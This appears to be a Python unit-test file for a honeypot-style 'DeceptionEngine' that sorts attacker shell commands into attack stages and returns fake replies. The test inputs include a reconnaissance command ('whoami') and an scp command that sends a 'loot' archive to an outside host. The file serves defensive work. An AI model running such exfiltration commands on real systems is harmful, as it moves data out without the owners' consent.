import unittest

from deception_engine.engine import DeceptionEngine


class TestDeceptionEngine(unittest.TestCase):
    def setUp(self) -> None:
        self.engine = DeceptionEngine()

    def test_recon_command_classification_and_stage_progression(self) -> None:
        result = self.engine.analyze("whoami", current_stage=0)

        self.assertEqual(result.behavior, "reconnaissance")
        self.assertEqual(result.stage, 1)
        self.assertEqual(result.decision, "allow_progress")
        self.assertEqual(result.response, "www-data")

    def test_exfiltration_forces_final_stage(self) -> None:
        result = self.engine.analyze("scp loot.tar.gz exfil@10.0.0.8:/tmp", current_stage=2)

        self.assertEqual(result.behavior, "exfiltration")
        self.assertEqual(result.stage, 4)
        self.assertEqual(result.decision, "allow_progress")

    def test_unknown_command_degrades_confidence(self) -> None:
        result = self.engine.analyze("custom_binary --do-weird-thing", current_stage=1)

        self.assertEqual(result.behavior, "unknown")
        self.assertEqual(result.stage, 1)
        self.assertEqual(result.decision, "degrade_confidence")


if __name__ == "__main__":
    unittest.main()
